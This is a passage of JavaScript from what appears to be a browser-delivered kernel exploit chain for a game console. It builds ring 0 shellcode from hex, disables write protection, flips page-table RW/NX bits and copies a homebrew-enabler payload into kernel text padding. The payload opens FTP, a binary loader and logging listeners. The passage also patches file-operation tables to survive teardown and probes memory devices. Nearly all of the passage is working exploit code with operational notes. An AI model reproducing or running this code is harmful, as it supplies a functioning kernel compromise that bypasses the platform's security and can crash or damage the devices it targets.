      say("[kp] [" + (n + 1) + "/" + KP_STEPS.length + "] rc=" + rc + " -- " + KP_STEPS[n][1]);
      if (n === 0 && rc !== 0) { say("[kp] init failed rc=" + rc); return false; }
    }
  }
  say("[kp] kpayload chain done, " + silent + " silent");
  await breathe();
  return silent === 0;
}/* ------------------------------------------------------- GoldHEN */

/* This image is not a payload in the sense hen.bin is. The first 0x50000
   bytes are a stub area -- a gate at 0x47c00, a trampoline at 0x47c40, a
   marker pair at 0x47e80 -- and the GoldHEN payload proper sits at 0x50000
   and is 636760 bytes, which together is exactly the file's length. The
   payload is not run in userland at all: it is copied into the kernel's text
   padding and main's chain is then driven one call at a time through
   syscall 11, so that a call which does not come back can be named instead
   of guessed. This follows the step order established in the Lua work.

   The buffer must be a fresh mmap, not an allocator's: a calloc buffer is
   not executable throughout -- measured, one page in eighteen -- and a ring 0
   jump into a page without the bit is a panic without a signal. A fresh
   mapping is executable throughout once the kernel patch is in. */
const GH = {
  tor: 0x47c00, tram: 0x47c40, mark: 0x47e80, kptr: 0x47b20,
  nlOff: 0x50000, nlLen: 636760,
  rvaPad: 0xb3c000, rvaKmem: 0x466540,  /* well0nez 14.00 originals — confirmed identical on 14.02 */
};

const GH_STEPS = [
  [0x12f35, "detect firmware, fill the pointer table"],
  [0x9ba88, "UI notice 'PhantomHEN'", { ptr: true, rdi: 0x99eeb, esi: 0x1f4 }],
  [0x5cc6,  "save the original pointer from [0x9b8c0]"],
  [0x945,   "kernel patches A"],
  [0xf92,   "kernel patches B"],
  [0x2a4d,  "testkit fake, kernel patches, ShellCore/ShellUI patches"],
  [0x244e,  "syscalls 11/0xc5/0xc6 -- the door runs through PhantomHEN from here"],
  [0x3306,  "0x2695 (54 kernel patches) + SceRemotePlay + exec handler"],
  [0x12f53, "notice 'PhantomHEN v2.4b18.12 loaded!'", { rdi: 0x99ef3, esi: 0 }],
  [0x32c4,  "inject klog      -> 3232"],
  [0x325a,  "inject FTP       -> 2121"],
  [0x328f,  "inject BinLoader -> 9090"],
  [0x31af,  "inject mono ELF  -> SceShellUI"],
  [0x1dd,   "last hook on sysent[591]; turns write protection back on"],
  [0x9bad0, "klog line '[PhantomHEN] All done!'", { ptr: true, rdi: 0x99f1e }],
];

/* The payload's BSS lives in the kernel's RX text padding, and it writes
   into it 83 times without bracketing. During main's chain those writes get
   through because every step is wrapped in wp_off/wp_on; GoldHEN's later
   syscall hooks run with CR0.WP=1 and fall over -- the delayed death that
   cost this project a day. One RW bit in the page directory entry that covers
   the padding fixes it. It does not survive a reboot.

   The Lua version drives every read through GoldHEN's own trampoline because
   that is its only way into ring 0. We already hold afterglow's gate, so this
   is plain reads and one write.

   Three cross-checks before anything is written. A guessed read of a kernel
   address cost two cold starts on the day this was first worked out. */
const PT = {
  g1: 0x1b2c394, g2: 0x1b2c398, kphys: 0x1b2c420, pmpml4: 0x1b2c3c0,
  padFrom: 0xb3c000, padTo: 0xbe35d8,  /* well0nez 14.00 originals */
};

function paddingRW(k, kbase) {
  const rd = function (a2) { return k.read_v(a2); };
  const kat = function (rva) { return plus(kbase, rva); };

  const g1 = rd(kat(PT.g1)), g2 = rd(kat(PT.g2));
  if (!g1 || !g2) { say("[rw] the dmap dwords are not readable"); return null; }
  /* DMAP = 0xffff800000000000 | (g1 << 39) | (g2 << 30) */
  const a1 = g1.low >>> 0, a2v = g2.low >>> 0;
  const dmap = v(((a2v & 3) * 0x40000000) >>> 0,
                 (0xffff8000 | ((a1 << 7) >>> 0) | (a2v >>> 2)) >>> 0);

  const kph = rd(kat(PT.kphys));
  if (!kph) { say("[rw] KPML4phys not readable"); return null; }
  /* the page directory root, as a kernel address through the direct map */
  const p4 = v((dmap.low + kph.low) >>> 0,
               (dmap.hi + kph.hi + (((dmap.low >>> 0) + (kph.low >>> 0) > 0xffffffff) ? 1 : 0)) >>> 0);

  const pm = rd(kat(PT.pmpml4));
  if (!pm || !same(pm, p4)) {
    say("[rw] kernel_pmap->pm_pml4 is " + (pm ? text(pm) : "unreadable")
        + ", the calculation says " + text(p4) + " -- nothing written");
    return null;
  }
  say("[rw] dmap " + text(dmap) + ", pml4 " + text(p4) + " confirmed against kernel_pmap");

  /* one entry per level, by index out of the virtual address */
  const target = kat(PT.padFrom);
  const i4 = (target.hi >>> 7) & 511;
  const i3 = (((target.low >>> 30) & 3) | ((target.hi & 127) << 2)) & 511;
  const i2 = (target.low >>> 21) & 511;

  const viaDmap = function (ent) {               /* entry -> next table, mapped */
    const pl = (ent.low & 0xfffff000) >>> 0, ph = (ent.hi & 0x000fffff) >>> 0;
    return v((dmap.low + pl) >>> 0,
             (dmap.hi + ph + (((dmap.low >>> 0) + pl > 0xffffffff) ? 1 : 0)) >>> 0);
  };

  const e4 = rd(plus(p4, i4 * 8));
  if (!e4 || (e4.low & 1) === 0) { say("[rw] pml4 entry " + i4 + " not present"); return null; }
  const e3at = plus(viaDmap(e4), i3 * 8);
  const e3 = rd(e3at);
  if (!e3 || (e3.low & 1) === 0) { say("[rw] pdp entry " + i3 + " not present"); return null; }
  if ((e3.low & 0x80) !== 0) { say("[rw] the pdp entry is a 1 GiB page -- not handled"); return null; }
  const e2at = plus(viaDmap(e3), i2 * 8);
  const e2 = rd(e2at);
  if (!e2 || (e2.low & 1) === 0) { say("[rw] pd entry " + i2 + " not present"); return null; }

  const big = (e2.low & 0x80) !== 0;
  if (!big) { say("[rw] the pd entry is not a large page -- the padding is split, not handled"); return null; }
  /* both ends of the padding have to sit inside this one 2 MiB page */
  if (((PT.padFrom >>> 21) !== (PT.padTo >>> 21))) {
    say("[rw] the padding crosses a 2 MiB boundary -- one entry is not enough");
    return null;
  }
  const needRW = (e2.low & 2) === 0;
  const needNX = (e2.hi & 0x80000000) !== 0;
  /* compute dmap address of padFrom: phys base from large PDE + page offset */
  const pPhysLo = (e2.low & 0xFFE00000) >>> 0;
  const pPhysHi = (e2.hi & 0x000FFFFF) >>> 0;
  const pOff    = PT.padFrom & 0x1FFFFF;
  const sumLo   = (dmap.low + pPhysLo + pOff) >>> 0;
  const carry   = (((dmap.low >>> 0) + pPhysLo + pOff) > 0xFFFFFFFF) ? 1 : 0;
  const dmapPad = v(sumLo, (dmap.hi + pPhysHi + carry) >>> 0);
  if (!needRW && !needNX) { say("[rw] the padding already carries RW+X, dmap " + text(dmapPad)); return dmapPad; }
  if (!needRW && needNX) { say("[rw] padding has RW but NX set -- clearing NX"); }

  const newLo = (e2.low | 2) >>> 0;
  const newHi = (e2.hi & 0x7fffffff) >>> 0;
  if (!k.write_v(e2at, v(newLo, newHi))) {
    say("[rw] the page directory entry is not writable"); return null;
  }
  const back = rd(e2at);
  if (!back || (back.low & 2) === 0) { say("[rw] the RW bit did not stick"); return null; }
  say("[rw] RW+X set on the pd entry at " + text(e2at) + ", dmap " + text(dmapPad));
  return dmapPad;
}

async function loadGoldhen(url, k, kbase, room, vorab) {
  const c = host();
  let blob = vorab || null;
  if (blob === null) {
    blob = await fetchBytes(url, "g");
    if (blob === null) return false;
  }

  if (blob.length !== GH.nlOff + GH.nlLen) {
    say("[g] " + blob.length + " bytes, expected " + (GH.nlOff + GH.nlLen)
        + " -- this is not the image this recipe describes");
    return false;
  }

  const size = (blob.length + 0x4fff) & ~0xfff;
  const m = sc(S.mmap, 0, size + 0x1000, 3, 0x1002, -1, 0);
  const buf = v(m.lo, m.hi);
  if (m.i32 === -1 || (buf.hi >>> 0) === 0) { say("[g] mmap failed, errno " + c.errno()); return false; }
  /* touch every page: the kernel writes in here, and a lazily mapped page
     would fault in ring 0 */
  for (let o = 0; o <= size; o += 0x1000) wr4(plus(buf, o), 0);
  if (sc(S.mprotect, buf, size + 0x1000, 7).i32 !== 0) {
    say("[g] mprotect rwx failed, errno " + c.errno()); return false;
  }
  /* Only the trampoline page is ever entered from this mapping. Executability
     here is per page, and that is measured, not assumed: page 0x47000 carries
     ring 0 code, page 0 does not -- a three byte probe there took the console
     (02.11. 14:27). So the gate stub and the trampoline live at 0x47c00/0x47c40
     and nothing else from this image is ever jumped to. */
  codeAt(buf, GH.tor).hex("4831c0").hex("4989ca").hex("0f05").hex("c3");

  /* Before ring 0 is sent in there, ask from ring 3. Touching a page with a
     write gives it RW and no X; an instruction fetch needs another fault to
     add it, and that fault taken in ring 0 on a userland page is the
     documented death. A plain `ret` entered with callAddr runs in ring 3
     instead: if the page carries no X the WebProcess dies and the console
     does not. Same question, a page instead of a console. */
  codeAt(buf, GH.tram + 0x200).hex("c3");
  const r3 = c.callAddr(plus(buf, GH.tram + 0x200), []);
  if (r3 === undefined || r3 === null) {
    say("[g] the trampoline page does not execute even in ring 3 -- stopping");
    return false;
  }
  say("[g] trampoline page executes in ring 3, so ring 0 may follow");

  for (let o = 0; o < blob.length; o += 8) {
    let lo = 0, hi = 0;
    for (let k = 0; k < 4; k++) lo |= (blob[o + k] || 0) << (8 * k);
    for (let k = 0; k < 4; k++) hi |= (blob[o + 4 + k] || 0) << (8 * k);
    c.p.write8(plus(buf, o), v(lo >>> 0, hi >>> 0));
  }
  say("[g] " + blob.length + " bytes at " + text(buf));

  /* the userland side of the gate, exactly as the ring 0 work uses it */
  const gate = codeAt(buf, GH.tor);
  gate.hex("4831c0").hex("4989ca").hex("0f05").hex("c3");


  let t = null;
  const tram = { n: 0 };
  const b1 = function (x) { wr1(plus(buf, GH.tram + tram.n), x); tram.n++; };
  const hex = function (h) { const u = unhex(h); for (let i = 0; i < u.length; i++) b1(u[i]); };
  const i32 = function (n) { for (let k = 0; k < 4; k++) b1(Math.floor(n / Math.pow(256, k)) % 256); };
  const q64 = function (q) { i32(q.low >>> 0); i32(q.hi >>> 0); };
  const callAbs = function (rva) { hex("48b8"); q64(plus(t, rva)); hex("ffd0"); };
  const wpOff = function () { hex("0f20c0"); hex("4825"); i32(0xfffeffff); hex("0f22c0"); };
  const wpOn  = function () { hex("0f20c0"); hex("480d"); i32(0x00010000); hex("0f22c0"); };
  const fire  = function () {
    const r = c.callAddr(plus(buf, GH.tor), [11, plus(buf, GH.tram)]);
    return r.lo >>> 0;
  };
  const markClear = function (s2) {
    wr4(plus(buf, GH.mark + s2 * 8), 0xDEADBEEF);
    wr4(plus(buf, GH.mark + s2 * 8 + 4), 0xDEADBEEF);
  };
  const markRead = function (s2) {
    return [rd4(plus(buf, GH.mark + s2 * 8)), rd4(plus(buf, GH.mark + s2 * 8 + 4))];
  };

  /* The Lua chain ran a 641 byte kernel patch set before any of this, and
     afterglow's fifteen are not the same set: the blob writes to 51 places,
     of which afterglow covers 25. The thirty it does not -- a block around
     0x125791 and three singles -- are what GoldHEN's own code expects to
     find. The blob is position independent, takes no arguments, fetches the
     kernel base itself through rdmsr and ends in ret, so it only has to be
     put somewhere ring 0 may run from. This mapping is, as just measured. */
  /* It does not go into this mapping. The Lua chain puts it in the libc text
     tail at rva 0x130730 -- the same room afterglow runs its own ring 0
     bodies from, and the only region here that is proven executable in ring 0
     by every call made so far. The three byte test above proved the page at
     +0x47000 and said nothing about any other, which is exactly the trap the
     Lua notes warn about: one page in eighteen. 641 bytes fit in the body
     area, +0xc0 to +0x400. afterglow rebuilds that body on its next use. */
  if (!(await runPatchSet(room))) return false;

  /* The Lua chain calls 0x144d and 0xce9 here. Their job is to work out the
     kernel base and leave it at +0x47b20, which step 4 then reads back -- we
     have had that base since [1] and it was checked against the gate at [7],
     so the two calls buy nothing.

     Skipping them is also what keeps this safe. They sit at image offset
     0x144d, on the mapping's second page; the trampoline sits at 0x47c40, on
     a page every call so far has already run from. Executability here is per
     page -- the Lua notes measured one page in eighteen on an allocator
     buffer -- and the three byte test proves only the page it ran on. With
     these two gone, the only code entered from this mapping is the
     trampoline, and everything else runs from the kernel's own padding. */
  /* The pre-stage calls 0x144d and 0xce9 only to work out the kernel base and
     leave it at +0x47b20. We have had that base since [1] and checked it
     against the gate at [7], and those two sit on a page ring 0 may not run
     from -- so they stay skipped and the value is written as they would have
     left it. */
  const kb = kbase;
  t = plus(kb, GH.rvaPad);
  wr8(plus(buf, GH.kptr), plus(kb, GH.rvaKmem));
  say("[g] kernel base " + text(kb) + " (from the exploit), padding " + text(t));

  /* before a single byte of GoldHEN goes into the padding */
  if (!paddingRW(k, kb)) { say("[g] stopping: the padding would stay read only"); return false; }

  /* the payload goes into the kernel's padding, not into a thread */
  tram.n = 0;
  wpOff();
  hex("48be"); q64(plus(buf, GH.nlOff));
  hex("48bf"); q64(t);
  hex("b9"); i32(GH.nlLen);
  hex("fc"); hex("f3a4");
  wpOn();
  hex("b8"); i32(0x5758); hex("c3");
  const cp = fire();
  if (cp !== 0x5758) { say("[g] copy into the padding returned 0x" + cp.toString(16)); return false; }
  say("[g] [3] " + GH.nlLen + " bytes into the padding");

  let good = 0, silent = 0;
  for (let n = 0; n < GH_STEPS.length; n++) {
    const rva = GH_STEPS[n][0], what = GH_STEPS[n][1], o = GH_STEPS[n][2] || {};
    markClear(0);
    tram.n = 0;
    wpOff();
    if (o.rdi !== undefined) { hex("48bf"); q64(plus(t, o.rdi)); }
    if (o.esi !== undefined) { hex("be"); i32(o.esi); }
    hex("31c0");
    if (o.ptr) { hex("48b8"); q64(plus(t, rva)); hex("488b00"); hex("ffd0"); }
    else callAbs(rva);
    hex("4898");
    hex("48b9"); q64(plus(buf, GH.mark));
    hex("488901");
    wpOn(); hex("31c0"); hex("c3");
    fire();
    const mk = markRead(0);
    if (mk[1] === 0xDEADBEEF) {
      say("[g] [" + (n + 1) + "] 0x" + rva.toString(16) + " did NOT come back -- " + what);
      silent++;
    } else {
      let rc = mk[0];
      if (mk[1] === 0xffffffff) rc = mk[0] - 0x100000000;
      good++;
      if (rc !== 0) say("[g] [" + (n + 1) + "] 0x" + rva.toString(16) + " rc=" + rc
                        + (rc === 3 ? " (target already injected)" : ""));
    }
  }
  say("[g] " + good + " of " + GH_STEPS.length + " calls returned, " + silent + " silent");
  return silent === 0;
}

/* ------------------------------------------------- defusing the handles */

/* Every attempt leaves device handles and a queue behind. Closing them during
   the run kills the console; leaving them kills it when the process dies,
   because neither teardown finishes -- the device close ends in
   destroy_dev_sched, and closing a queue walks its notes and detaches each
   one from a device that is gone.

   So neither path is taken. Both operation tables are copied into the zero
   filled tail of kernel text, the close entry of each copy is pointed at an
   `xor eax,eax ; ret`, and the handles are rehung onto the copies. The cdevs
   leak until reboot, which is harmless.

   In a browser this is not optional and not something to do later: the page
   can go away at any moment, and that moment is the one that hangs. */
const PADDING = 0x0b3a300;            /* 14.02: 0xb39d98 is .eh_frame; text padding gap starts 0xb3a298 */
const OFF_STUB = 0x100, OFF_DEVS = 0x110, OFF_QUEUES = 0x170;
const RET0 = 0x00c3c031;             /* xor eax,eax ; ret */

/* The rehang used to be two ring 0 reads and sometimes a write per handle,
   each its own gate entry -- some 660 of them for 220 handles, in a row. The
   same arithmetic as the spray: put the loop in ring 0 and it is one entry.
   The two bodies below were checked against a disassembler before they were
   ever sent, because a wrong jump displacement here is a dead console. */
function rehangRing0(k, room, ofs, list, from, copy) {
  if (!list.length || list.length > 256 || !from) return null;
  for (let i = 0; i < list.length; i++) wr4(plus(room, STAGE + i * 4), list[i]);
  const c = k.begin();
  c.hex("31c0");                                   /* moved = 0 */
  c.hex("48be").qw(plus(room, STAGE));             /* rsi = the fd list */
  c.hex("48b9").qw(splitNum(list.length));         /* rcx = how many */
  c.hex("49b8").qw(ofs);                           /* r8  = open file array */
  c.hex("49b9").qw(from);                          /* r9  = the table to replace */
  c.hex("49ba").qw(copy);                          /* r10 = our copy */
  c.hex("4885c9").hex("7421").hex("486316").hex("4883c604").hex("48ffc9");
  c.hex("4d8b1cd0").hex("4d85db").hex("74e8").hex("4d394b08").hex("75e2");
  c.hex("4d895308").hex("ffc0").hex("ebda");
  c.hex("48ba").qw(plus(room, OUT)).hex("488902");
  if (!k.run()) return null;
  return rd4(plus(room, OUT));
}

function countOffRing0(k, room, ofs, list, copy) {
  if (!list.length || list.length > 256) return null;
  for (let i = 0; i < list.length; i++) wr4(plus(room, STAGE + i * 4), list[i]);
  const c = k.begin();
  c.hex("31c0");
  c.hex("48be").qw(plus(room, STAGE));
  c.hex("48b9").qw(splitNum(list.length));
  c.hex("49b8").qw(ofs);
  c.hex("49ba").qw(copy);
  c.hex("4885c9").hex("741d").hex("486316").hex("4883c604").hex("48ffc9");
  c.hex("4d8b1cd0").hex("4d85db").hex("7406").hex("4d395308").hex("74e2");
  c.hex("ffc0").hex("ebde");
  c.hex("48ba").qw(plus(room, OUT)).hex("488902");
  if (!k.run()) return null;
  return rd4(plus(room, OUT));
}

function teardown(k, kbase, ofs, devs, queues, room) {
  const kat = function (rva) { return plus(kbase, rva); };
  const fileOf = function (fd) { return k.read_v(plus(ofs, fd * 8)); };

  const stub = kat(PADDING + OFF_STUB);
  const dtab = kat(PADDING + OFF_DEVS);
  const qtab = kat(PADDING + OFF_QUEUES);

  say("[t] reading the padding at " + text(stub));
  const there = k.read_v(stub);
  if (!there) { say("[t] kernel text not readable at " + text(stub)); return false; }
  say("[t] it holds " + text(there));
  if ((there.low >>> 0) === (RET0 >>> 0)) {
    say("[t] the stub is already there from an earlier run");
  } else if (isZero(there)) {
    if (!k.write_v(stub, v(RET0, 0))) { say("[t] kernel text not writable"); return false; }
    const back = k.read_v(stub);
    if (!back || (back.low >>> 0) !== (RET0 >>> 0)) { say("[t] the stub did not stick"); return false; }
  } else {
    say("[t] something else is at " + text(stub) + ": " + text(there)); return false;
  }

  const clone = function (from, to, what) {
    for (let i = 0; i <= 10; i++) {
      let q = k.read_v(plus(from, i * 8));
      if (!q) { say("[t] " + what + " unreadable at +0x" + (i * 8).toString(16)); return false; }
      if (i === 7) q = stub;                       /* fo_close */
      if (!k.write_v(plus(to, i * 8), q)) { say("[t] " + what + " not writable"); return false; }
    }
    const c = k.read_v(plus(to, 0x38));
    return c !== null && same(c, stub);
  };

  /* Taking the table from the first handle is wrong on a second run: that one
     already points at our copy, and every handle still on the original would
     then look foreign and be skipped. */
  const original = function (list, copy) {
    for (let i = 0; i < list.length; i++) {
      const f = fileOf(list[i]);
      if (f && inHeap(f)) {
        const cur = k.read_v(plus(f, 0x08));
        if (cur && inText(cur) && !same(cur, copy)) return cur;
      }
    }
    return null;
  };
  const ready = function (copy) {
    const c = k.read_v(plus(copy, 0x38));
    return c !== null && same(c, stub);
  };
  const rehang = function (list, from, copy) {
    let moved = 0;
    for (let i = 0; i < list.length; i++) {
      const f = fileOf(list[i]);
      const cur = (f && inHeap(f)) ? k.read_v(plus(f, 0x08)) : null;
      if (cur && same(cur, copy)) moved++;
      else if (cur && from && same(cur, from) && k.write_v(plus(f, 0x08), copy)) moved++;
    }
    return moved;
  };

  say("[t] looking for the device table across " + devs.length + " handles");
  const devOps = original(devs, dtab);
  if (devOps) {
    if (!ready(dtab) && !clone(devOps, dtab, "device table")) return false;
  } else if (!ready(dtab)) {
    say("[t] no device table to copy -- nothing done"); return false;
  }
  let moved = rehangRing0(k, room, ofs, devs, devOps, dtab);
  if (moved === null) { say("[t] rehanging one at a time"); moved = rehang(devs, devOps, dtab); }
  say("[t] " + moved + " of " + devs.length + " handles on the copy");

  let movedq = 0;
  if (queues && queues.length) {
    const qOps = original(queues, qtab);
    if (qOps && !same(qOps, devOps || qtab)) {
      if (ready(qtab) || clone(qOps, qtab, "queue table")) movedq = rehang(queues, qOps, qtab);
    } else if (ready(qtab)) movedq = queues.length;
  }
  say("[t] " + movedq + " of " + (queues ? queues.length : 0) + " queues on the copy");

  /* A neutralised close entry is not the whole story: exit1() also runs
     knote_fdclose() for every descriptor, and that does not go through
     fo_close. Our notes hang on clones freed long ago, so walking them at
     exit reads dead memory. kqueue_close takes the note array length from
     the high half of the quadword at kq+0xa0; with it at zero nothing is
     walked at all. */
  let notes = 0;
  for (let i = 0; queues && i < queues.length; i++) {
    const f = fileOf(queues[i]);
    if (!f || !inHeap(f)) continue;
    const kq = k.read_v(f);                        /* f_data sits at the front */
    if (!kq || !inHeap(kq)) continue;
    const w = k.read_v(plus(kq, 0xa0));
    if (!w) continue;
    if ((w.hi >>> 0) !== 0) { if (k.write_v(plus(kq, 0xa0), v(w.low, 0))) notes++; }
    else notes++;
  }
  say("[t] note lists emptied on " + notes + " of " + (queues ? queues.length : 0) + " queues");

  let left = countOffRing0(k, room, ofs, devs, dtab);
  if (left === null) {
    left = 0;
    for (let i = 0; i < devs.length; i++) {
      const f = fileOf(devs[i]);
      const cur = (f && inHeap(f)) ? k.read_v(plus(f, 0x08)) : null;
      if (!(cur && same(cur, dtab))) left++;
    }
  }
  if (left === 0 && moved > 0) { say("[t] all " + devs.length + " handles are on the copy"); return true; }
  say("[t] " + left + " handles are still on the original -- the page must not go away");
  return false;
}

/* ------------------------------------------------------------ the probe */

/* ------------------------------------------------- deep node probe (p5)

   A mapping that succeeds is only half an answer. What decides whether a node
   can carry a primitive is whether it behaves like memory: does lseek honour
   an offset, does read() at the same offset return the same bytes twice, does
   the mapping agree with read(), and does a second descriptor see the same
   window. A node that accepts mmap but answers everything with zeros is a
   decoy, and finding that out here saves a second build and a second tester
   cycle.

   Writes are opt-in (?poke=1) because the mapping may be real physical
   memory: poking it can corrupt the kernel or panic the console. */
function probeNodeDeep(dev, fd, mode, size, mr, mrOk, mw, mwOk) {
  const mapAt = mrOk ? v(mr.lo, mr.hi) : (mwOk ? v(mw.lo, mw.hi) : null);
  if (!mapAt && !(size > 0)) return;      /* nothing to characterise */

  const POKE = (function () {
    try { return new URLSearchParams(location.search).get("poke") === "1"; }
    catch (e) { return false; }
  })();

  const rb = alloc(64);
  const fld = function (r) {
    return r.hex ? r.hex : (r.n === 0 ? "eof" : "e" + r.err);
  };
  /* read 8 bytes, optionally after seeking. Only nodes that mapped or report
     a size get here, so a blocking node (a tty, say) is not in the set. */
  const rd = function (off) {
    if (off !== null) {
      const s = sc(S.lseek, fd, off, 0);
      if (s.i32 === -1) return { err: host().errno() };
    }
    wipe(rb, 64);
    const n = sc(S.read, fd, rb.at, 8).i32;
    if (n < 0) return { err: host().errno() };
    if (n === 0) return { n: 0 };
    return { n: n, hex: hxN(rb.u8, 8) };
  };

  const a0 = rd(0);
  const a1 = rd(0x1000);
  const big = sc(S.lseek, fd, 0x1000000, 0);
  const bigStr = big.i32 === -1 ? ("e" + host().errno()) : "ok";
  const s1 = rd(0);
  const stable = (a0.hex && s1.hex && a0.hex === s1.hex) ? "yes" : "no";

  /* does the mapping agree with read()? a diff means the map is not the
     same window the read path serves, which is a different (and worse) bug */
  let mapSame = "-";
  if (mapAt && a0.hex) {
    try { mapSame = (hxAt(mapAt, 8) === a0.hex) ? "same" : "diff"; }
    catch (e) { mapSame = "unreadable"; }
  }

  /* a second descriptor: same backing window, or an independent one? */
  let twin = "-";
  const fd2 = sc(S.open, cstr(dev).at, mode === "rw" ? 2 : 0).i32;
  if (fd2 >= 0) {
    const b2 = alloc(64);
    let t;
    const s = sc(S.lseek, fd2, 0, 0);
    if (s.i32 === -1) t = { err: host().errno() };
    else {
      wipe(b2, 64);
      const n = sc(S.read, fd2, b2.at, 8).i32;
      t = n < 0 ? { err: host().errno() }
                 : (n === 0 ? { n: 0 } : { hex: hxN(b2.u8, 8) });
    }
    twin = fld(t) === "eof" ? "eof"
         : (t.hex ? (a0.hex && t.hex === a0.hex ? "same" : "diff") : fld(t));
    sc(S.close, fd2);
  }

  say("probe mem    " + dev + " rd0=" + fld(a0)
      + " n=" + (a0.n === undefined ? "-" : a0.n));
  say("probe mem2   " + dev + " off1k=" + fld(a1)
      + " big=" + bigStr + " stable=" + stable + " map=" + mapSame
      + " twin=" + twin);

  if (POKE && mwOk && mapAt) {
    const POFF = 0x40;
    let orig;
    try { orig = rd4(plus(mapAt, POFF)); } catch (e) { return; }
    try {
      wr4(plus(mapAt, POFF), 0xbeefcafe);
      const back = rd4(plus(mapAt, POFF));
      wr4(plus(mapAt, POFF), orig);                 /* put it back */
      const rest = rd4(plus(mapAt, POFF)) === orig ? "yes" : "no";
      say("probe poke   " + dev + " off=0x40 read=" + back.toString(16)
          + " restored=" + rest);
    } catch (e) {
      say("probe poke   " + dev + " threw " + (e && e.message));
    }
  }
}

/* Fires nothing. It opens device nodes without closing them, which is what
   the exploit does anyway, and it opens and closes sockets. No unit is spent:
   a unit is only spent when its clone is freed, and nothing is freed here. */
/* ------------------------------------------- read/write path probe (p7)

   Two corrections over p6.

   First, p6 conflated two syscalls. Its reader seeked before every read and
   reported whichever errno came back, so an ENODEV from lseek was printed as
   if read() had refused. read() was in fact never called on the nodes that
   mattered. Separated here: the seek result and the read result are reported
   side by side, and there is a read with no lseek in front of it at all --
   which is the only form that works on a device implementing read() but not
   lseek().

   Second, p6 treated a refused mmap as final. EPERM and EACCES are policy
   answers that depend on the flags they were asked with, so the same mapping
   is retried across shared/private and read/write/offset permutations before
   the route is called dead. */
function probeReadPath(dev) {
  const POKE = (function () {
    try { return new URLSearchParams(location.search).get("poke") === "1"; }
    catch (e) { return false; }
  })();

  /* O_RDWR|O_NONBLOCK = 2|4, then O_RDONLY|O_NONBLOCK = 4 */
  let fd = sc(S.open, cstr(dev).at, 6).i32;
  let mode = "rw";
  if (fd < 0) { fd = sc(S.open, cstr(dev).at, 4).i32; mode = "ro"; }
  if (fd < 0) {
    say("probe rd     " + dev + " open=e" + host().errno());
    return;
  }

  const rb = alloc(64);
  const fld = function (r) {
    if (r.hex) return r.hex;
    return r.n === 0 ? "eof" : "e" + r.err;
  };
  const seek = function (off) {
    const s = sc(S.lseek, fd, splitNum(off), 0);
    return s.i32 === -1 ? host().errno() : 0;
  };
  /* no seek: whatever the file position already is */
  const readNow = function () {
    wipe(rb, 64);
    const n = sc(S.read, fd, rb.at, 8).i32;
    if (n < 0) return { err: host().errno() };
    if (n === 0) return { n: 0 };
    return { n: n, hex: hxN(rb.u8, n) };
  };

  /* an lseek to zero on a fresh descriptor cannot move it anywhere, so the
     read that follows is still a read of offset 0 even if the seek failed */
  const seekErr = seek(0);
  const raw = readNow();

  let o0 = { err: seekErr }, o1k = { err: seekErr },
      o1m = { err: seekErr }, o4g = { err: seekErr };
  let adv = "-", stable = "-";
  if (!seekErr) {
    seek(0); o0 = readNow();
    const second = readNow();                 /* no seek: did position move? */
    adv = (o0.hex && second.hex && o0.hex !== second.hex) ? "yes" : "no";
    let e;
    e = seek(0x1000);       o1k = e ? { err: e } : readNow();
    e = seek(0x100000);     o1m = e ? { err: e } : readNow();
    e = seek(0x100000000);  o4g = e ? { err: e } : readNow();
    e = seek(0);            const again = e ? { err: e } : readNow();
    stable = (o0.hex && again.hex && o0.hex === again.hex) ? "yes" : "no";
  }

  say("probe rd     " + dev + " mode=" + mode
      + " seek=" + (seekErr ? "e" + seekErr : "ok")
      + " raw=" + fld(raw)
      + " o0=" + fld(o0)
      + " o1k=" + fld(o1k)
      + " o1m=" + fld(o1m)
      + " o4g=" + fld(o4g)
      + " adv=" + adv + " stable=" + stable);

  /* Writing back the exact bytes that were just read tests the write path
     without changing a single bit of the backing store -- the only safe way to
     ask "is this writable" of something that may be kernel memory. */
  if (POKE && mode === "rw" && o0.n >= 4) {
    const e0 = seek(0);
    const back = e0 ? { err: e0 } : readNow();   /* rb now holds offset 0 */
    let wb;
    if (back.n >= 4) {
      const e = seek(0);
      if (e) wb = "e" + e;
      else {
        const n = sc(S.write, fd, rb.at, 4).i32;
        wb = n < 0 ? ("e" + host().errno()) : ("ok(" + n + ")");
      }
      const e2 = seek(0);
      const after = e2 ? { err: e2 } : readNow();
      const same = (back.hex && after.hex && back.hex === after.hex) ? "yes" : "no";
      say("probe rdw    " + dev + " wb=" + wb + " same=" + same);
    } else say("probe rdw    " + dev + " wb=skipped(reread " + fld(back) + ")");
  } else if (POKE && mode === "rw") {
    say("probe rdw    " + dev + " wb=skipped(" + fld(o0) + ")");
  }

  sc(S.close, fd);
}

/* ---------------------------------------- mmap permutation probe (p7)

   EPERM and EACCES come from a policy check that sees the flags it was asked
   with. A driver that refuses a writable shared mapping may still serve a
   read-only private one, so the same node is asked across the permutations
   before the route is called dead. Nothing is written: every trial maps and
   is unmapped without touching a byte. */
function probeMmapMatrix(dev) {
  const trials = [
    ["rd/priv",    1, 2,          0],
    ["rw/priv",    3, 2,          0],
    ["wr/priv",    2, 2,          0],
    ["rd/shr+4k",  1, 1,          0x1000],
    ["rw/shr+4k",  3, 1,          0x1000],
    ["rd/shr+1m",  1, 1,          0x100000],
  ];
  const parts = [];
  let any = false;
  const MUNMAP = 73;                    /* not in S: must not become a blocker */
  for (let i = 0; i < trials.length; i++) {
    const t = trials[i];
    let fd = sc(S.open, cstr(dev).at, 6).i32;
    let mode = "rw";
    if (fd < 0) { fd = sc(S.open, cstr(dev).at, 4).i32; mode = "ro"; }
    if (fd < 0) { parts.push(t[0] + "=open-e" + host().errno()); continue; }
    const m = sc(S.mmap, 0, 0x1000, t[1], t[2], fd, t[3]);
    const ok = m.i32 !== -1 && m.i32 !== 0;
    if (ok) {
      any = true;
      /* drop the mapping again so the probe leaves nothing pinned; if the
         stub is not resolvable the single page stays mapped, which is
         harmless for a run that ends anyway. */
      const st = stubFor(MUNMAP);
      if (st) { try { host().callAddr(st, [v(m.lo, m.hi), 0x1000]); } catch (e) {} }
      parts.push(t[0] + "=ok");
    } else parts.push(t[0] + "=e" + host().errno());
    sc(S.close, fd);
  }
  say("probe mmap   " + dev + " " + parts.join(" ") + (any ? " <-- MAPPABLE" : ""));
}

/* ---------------------------------- memory-device map probe (p10)

   The sandbox listing is short and fixed: dipsw, random, urandom, dmem0, dce,
   rng. Two of those are memory devices with their own cdevsw methods instead
   of the generic stubs every other node shares:

       /dev/dmem0   d_open        0xffffffffca90c280  (credential-bit test)
                    d_ioctl       0xffffffffca90c320
